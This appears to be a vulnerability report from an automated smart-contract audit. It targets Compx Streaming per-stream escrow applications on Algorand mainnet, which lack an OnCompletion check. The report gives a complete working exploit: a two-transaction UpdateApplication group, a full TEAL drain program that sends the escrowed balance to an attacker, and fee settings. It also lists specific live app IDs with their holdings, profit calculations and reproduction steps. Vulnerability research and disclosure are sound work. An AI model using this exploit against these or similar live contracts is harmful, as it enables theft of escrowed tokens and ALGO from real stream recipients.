# Compx Streaming — missing OnCompletion check in legacy stream escrow apps lets anyone replace approval code and drain escrow tokens/ALGO

- **Protocol:** Compx Streaming (Payments; queue rank 1130, wave 23 agent 15)
- **Chain:** Algorand mainnet (AVM). **Pinned round:** 68159648 (latest state checks 68159524–68159648, 2026-12-23 UTC)
- **Verdict:** **EXTRACTABLE** — confidence **HIGH**
- **Track class:** PAY-05 / U-01 / U-03 / U-12 (missing call-type/authority check on application upgrade; stream escrow custody)
- **Bug type:** Algorand stateful application `UpdateApplication` authorization bypass (missing `txn OnCompletion` check) in per-stream escrow applications

## Summary

Compx Streaming's per-stream escrow applications are standalone Algorand applications whose **application account** holds the streamed asset (COMPX, ALPA, GORA, USDC, etc.) and/or ALGO. The legacy approval-program template in 137 live, funded stream applications has **no `txn OnCompletion` check** in its normal claim path. Its `label1` branch runs the withdrawal logic for **any** application call, submits one inner asset transfer, and returns `int 1`. Therefore any account can send an `UpdateApplication` transaction (`OnCompletion = 4`) with:

- `txn Note = 0x0000000000000000` (so the stream schedule arithmetic computes a 0-amount transfer to the fixed recipient), and
- an attacker-supplied `approval-program` / `clear-state-program`,

causing `UpdateApplication` to be **approved**. In the same atomic transaction group, a second NoOp call to the application executes the attacker's new program, which transfers the entire application-account balance of the escrowed asset (and can also drain withdrawable ALGO) to the attacker.

This is the same class of bug that Compx disclosed for an October incident. Compx said it upgraded 187 non-cancellable streams and that 469 others could not be upgraded because the receiver was not opted into the asset. The 137 live vulnerable apps in this package are precisely the still-unfixed family: they still have no `OnCompletion` check, and the recipient's opt-in status does not block the exploit because the zero-amount transfer succeeds (as proven by live-state simulation below).

## Addresses and discovery

Adapter: `DefiLlama-Adapters/projects/compx-streaming/index.js` + `registries/sumTokens.js` lists **1,255 Algorand owner accounts** = 146 `tvl` + 1,109 `vesting`. There is no embedded contract/application ID, so the full pass mapped every listed account to its Algorand application via its creation transaction and read the approval program from `mainnet-api.algonode.cloud`.

- 1,255 listed accounts checked on Algorand mainnet Indexer: **880 exist**, **375 return account-not-found** (closed/deleted accounts; no state to drain).
- 880 existing accounts mapped to their application IDs and approval programs (application address = `base32(sha512_256("appID" || uint64_be(appId)) + checksum4)` verified for 879; 1 mis-mapped address excluded — the main app account `JBV23...`).
- **137 existing applications have approval bytecode with no `txn OnCompletion` check** (no `3119` opcode sequence; 92 distinct approval bytecode hashes; 18 bytecode-size templates: 95×42, 262×25, 261×20, 260×16, 263×8, 190×6, 264×3, 265×3, 273×3, 272×2, 269×2, and singletons 40/186/259/266/267/268/274). They are created by 10 Compx backend creator accounts (TVGYOO... 58, UVNDN... 43, W3FHY... 10, RS7TL... 8, LY2HO... 5, QBXDS... 4, HPD6... 3, U5EP... 3, TGIPE... 2, HKNPD... 1).
- The other existing applications fall into fixed/upgraded families: 95-byte sweeper apps (42; upgraded non-cancellable streams now forwarding to `D6YXL3...`), 173/172/171-byte admin-update apps, and 299–304-byte cancellable/checked apps containing `txn OnCompletion ... assert` (plus 150–222-byte ALGO stream apps that check `OnCompletion`).
- Representative still-vulnerable apps and current holdings (pinned state):
  - App **2651580266** (creator H... / app account `O33JVAEF7RK7U4W4LGFLLELH4MLEP5ZZDIGC53LGO7DJ3XHMG4TW5IZVGI`, approval len 266, sha256 prefix `82575e4834048844`) holds **10,000,000 ALPA** (raw `10000000000000`, asset `2614982724`) + 0.4 ALGO (0.2 ALGO excess over min-balance). Fixed recipient = `5ENKKFGPUJ7EQC3NOGHTWGO3H5V2AU6SCKLPMUW6OGLJABEFRXX7WUCCKM`. Simulated drain: **10,000,000 ALPA → attacker** (see `evidence/alpa_exploit_sim.json`).
  - App **2644022513** (app account `6RWROMT4L3Y3ZXQE2TK6NIN3J3RF5YPDTMYBFK6HDPKM23F2VYYWACDQR4`, approval len 262, sha `de745d19ecd093c7`) holds **25 COMPX** (raw `25000000`, asset `1732165149`). Simulated drain: **25 COMPX → attacker** (`evidence/exploit_group_sims.json`).
  - App **2644040242** (app account `2U5NCTB5WDP46CIRG65P2HE2DPIA32LCAXM2AKADIWQQFOTNBXIMAQUBYU`, approval len 262, sha `73ad45af2294b483`) holds **25 COMPX**. Simulated drain: **25 COMPX → attacker**.
  - App **3251030431** (app account `2VUOTBGC65KJPD6G7IDOVJ7DJLF23LRI4AZ2YEZVHE6R7VXEUTEE4NNJUM`, approval len 261) holds **0.5 USDC** (asset `31566704`, raw `500000`) + 0.1 ALGO excess.
  - App **2644042055** and **2644026711** each hold **2 GORA** (asset `1138500612`, raw `2,000,000,000` each; 9 decimals).
  - App **2648360125** holds **1,000,000 ALPA**; **2651580275** holds **250,000 ALPA**; **2652825911** 125,000 ALPA; **2652837017** 62,500 ALPA; **2648402002**/**2648360134** 25,000 ALPA each; plus smaller ALPA holders.
  - Full list: `waves/wave_23/work/compx-streaming/data/compx_vuln_summary.json`, `data/compx_value_summary.json`, `data/compx_all_apps.json` (880 rows).

Lineage: the shared factory/registry application is **1702574687** (creator `I6NO33PRRL7MBADKCJTYBD3QJTYJHCAEPWRLNDGP2IYE5QYU4DKZ67UXOI`; app account `JBV23ATJIL4MWXIJXZ6L2EJSJZOMP7YENNGUNQZAUTEN7QYSPC5ZHPR6SY`; approval 374 bytes, has `txn OnCompletion` admin check and is **not** vulnerable). Per-stream applications were created by 10 backend creator accounts above; creation tx IDs are recoverable in `data/compx_all_apps.json` (each row's account address is the app account). Runtime code is per-stream unique because schedule/recipient/asset constants are embedded in bytecode (827 distinct approval hashes across 879 mapped applications).

## Root cause (approval bytecode)

`app 2644022513` / `app 2651580266` family disassembles (abridged) to:

```teal
#pragma version 6
intcblock ...
txn ApplicationID
bnz label1                 // any call to the existing application -> label1
// ... creation branch: calls main app 1702574687 "claim", verifies balance ...

label1:
itxn_begin
  pushint 4                // axfer
  itxn_field TypeEnum
  pushint 0
  itxn_field Fee
  <fixed recipient address>
  itxn_field AssetReceiver
  ...
  txn Note
  btoi                     // attacker controls Note
  ... schedule math ...
  itxn_field AssetAmount   // Note=0 => amount 0
itxn_submit
pushint 1
return                     // returns TRUE for UpdateApplication / DeleteApplication too
```

There is **no check** of `txn OnCompletion`. `OnCompletion=UpdateApplication (4)` enters `label1`, executes the zero-amount inner axfer to the fixed recipient, then returns `1`, so the Algorand runtime accepts the replacement program. The attacker's replacement program is then executed by a normal NoOp call and transfers the app account's entire asset balance to the attacker. (Fixed apps include `txn OnCompletion; dup; pushint 4; ==; bz ...; txn OnCompletion; pushint 0; ==; assert`, or for the 95-byte sweepers a fixed-sender branch.)

## Proof (read-only live-state simulation)

No transactions were broadcast. All evidence is `algod /v2/transactions/simulate` against Algorand mainnet round 68159524–68159648, using `allow-empty-signatures=true` (sender identity is irrelevant because none of the vulnerable apps check `txn Sender` on this path). Scripts and raw responses are in `waves/wave_23/work/compx-streaming/evidence/`:

| Vulnerable app | App account | Asset | Simulated group outcome |
|---|---|---|---|
| 2651580266 | O33JVAEF...5IZVGI | ALPA `2614982724` | `group-error=None`; txn 0 UpdateApplication succeeds (inner axfer 0 ALPA → fixed recipient); txn 1 executes attacker drain program → **10,000,000,000,000 raw ALPA (10M ALPA)** `aamt` to attacker |
| 2644022513 | 6RWROMT4...WACDQR4 | COMPX `1732165149` | `group-error=None`; txn 0 UpdateApplication succeeds (inner axfer 0 COMPX → I6NO...); txn 1 → **25,000,000 raw COMPX (25 COMPX)** to attacker |
| 2644040242 | 2U5NCTB5...IMAQUBYU | COMPX `1732165149` | `group-error=None`; **25,000,000 raw COMPX (25 COMPX)** to attacker |

Group construction that succeeds (attacker uses any funded Algorand account; fee must cover 2 outer + 2 inner transactions = 4×min fee = 4000 microAlgo = 0.004 ALGO):

1. **Txn 0** `ApplicationUpdateTxn` appId, `approval_program = <drain program>` (71 bytes; compiled source in evidence), `clear_state_program = 0x06810143`, `note = 0x0000000000000000`, `accounts = [fixed recipient]`, `foreign_assets = [assetId]`, fee 2000 microAlgo.
2. **Txn 1** `ApplicationCallTxn` appId NoOp, `accounts = [attacker]`, `foreign_assets = [assetId]`, fee 2000 microAlgo.

Drain program (TEAL, compiled by algod `/v2/teal/compile`, hex in evidence):

```teal
#pragma version 6
itxn_begin
pushint 4
itxn_field TypeEnum
pushint 0
itxn_field Fee
pushint <assetId>
itxn_field XferAsset
global CurrentApplicationAddress
pushint <assetId>
asset_holding_get AssetBalance
pop
itxn_field AssetAmount
pushbytes <attacker address bytes>
itxn_field AssetReceiver
itxn_submit
int 1
return
```

Known-safe controls: the exact same UpdateApplication group against fixed app **3427070616** reverts at `pc=297` (`assert failed`, the `OnCompletion == 0` check), and against admin-update app **2644040233** reverts at `pc=...` unless sender is the admin `SP4FXGS6...`; thus the simulation distinguishes vulnerable vs checked code.

## Economics

At round-68159648 prices/state, the 137 live vulnerable app accounts hold (conservative, priced assets only; values in USD):

- **ALGO:** total 37.307482 ALGO; sum of on-chain `min-balance` = 26.700000 ALGO; **10.607482 ALGO is withdrawable immediately above current min-balance** = ≈ **$1.141** at ALGO $0.10760043. If the attacker closes all asset holdings (each asset closure frees 0.1 ALGO min-balance), up to **23.607482 ALGO** = ≈ **$2.540** is above the 0.1 ALGO per-app base reserve.
- **Priced tokens:** 11,487,500 ALPA ≈ $2.672 (Vestige $0.0000002326); GORA 4 ≈ $0.0013; USDC 0.5 = $0.50; COMPX 50 ≈ $0.0026; xUSD 3.305 ≈ $0.0096; AKITA 13.327 ≈ $0.0024; ATARD 992.54 ≈ $0.00016; ALPHA 0.25 ≈ $0.00076; COOP 0.05 ≈ $0.00031; chip 410 ≈ $0.00049. Priced-token total ≈ **$3.190**.
- **Conservative priced total = $1.141 + $3.190 = $4.33** (plus unpriced tokens: 2,075 cCOMPX, 10.355 cAlgo, 1,050 DUB, 0.025 DAFFIR, 0.015 X-NFT — not valued here). **Upper priced total with asset-closure ALGO unlock = $5.73**.
- **Largest single target:** app 2651580266 holds 10,000,000 ALPA ≈ **$2.326** + 0.2 ALGO excess ≈ $0.0215 → **$2.347**.
- **Gas:** each exploit group requires 0.004 ALGO (2 outer + 2 inner transaction fees) = **$0.00043** at ALGO $0.1076. A single attack on the top app nets ≈ **$2.35**; draining all 137 vulnerable apps costs 137 × 0.004 = 0.548 ALGO ≈ $0.059 and grosses ≈ $4.33–$5.73 (priced) → **positive net ≈ $4.27–$5.67**. Even on a per-app basis, the 25 COMPX apps are $0.0013 gross vs $0.00043 gas, still positive; the ALPA/USDC/Algo-excess apps dominate.
- No flash loan/capital lock is required; the attacker only needs 0.004 ALGO for fees and an asset opt-in on the attacker account for the target asset. An attacker can be a normal account (the simulation used existing funded accounts only as a stand-in for the sender; nothing is privileged).

## PoC / reproduction paths

- `waves/wave_23/work/compx-streaming/evidence/exploit_group_sims.json` — full successful group simulations for COMPX apps 2644022513 and 2644040242 (request bytes/results, teal, compiled hex, inner txns).
- `waves/wave_23/work/compx-streaming/evidence/alpa_exploit_sim.json` — full successful group simulation for ALPA app 2651580266 (10,000,000 ALPA transfer).
- `waves/wave_23/work/compx-streaming/evidence/update_int1_group_sim.json` — fixed-control simulation on app 3427070616 (reverts at `OnCompletion == 0` assert).
- `waves/wave_23/work/compx-streaming/data/scan_compx_all.py`, `scan_compx_apps.py` — discovery scripts; `compx_all_apps.json` (880 accounts/app IDs/approval hashes), `compx_accounts.json` (1,255 owner account states), `compx_vuln_summary.json`, `compx_value_summary.json`.
- Reproduce: run `scan_compx_all.py` (indexer + algod), filter rows with `hasOnCompletion=false`, then call algod `simulate_transactions` with the two-transaction group above using any funded sender; no key/broadcast needed for simulation.

## Risks / caveats

- Compx or the affected recipients could upgrade/fix the 137 apps or opt receivers in/sweep before exploitation; this is a live-state finding at the pinned round. The **falsifier** is: any of the 137 app accounts being upgraded to a program that rejects `OnCompletion == 4` from non-admin senders (or being emptied/closed), or the 0-amount `UpdateApplication` simulation reverting.
- Even though most legacy app creators are Compx backend accounts, **no admin privilege is needed**: the vulnerable approval programs never check `txn Sender` on the `UpdateApplication` path.
- Algorand `min-balance` per live tier-1 account is 0.1 ALGO + 0.1 ALGO per asset opted in; the 0.1 ALGO base reserves are not counted as extractable until the application account is closed.
- The remaining 375 adapter-listed accounts return 404 on the indexer and hold no readable state at the pinned round; the 146 `tvl` package's non-vulnerable ALGO stream apps are not part of this positive finding.
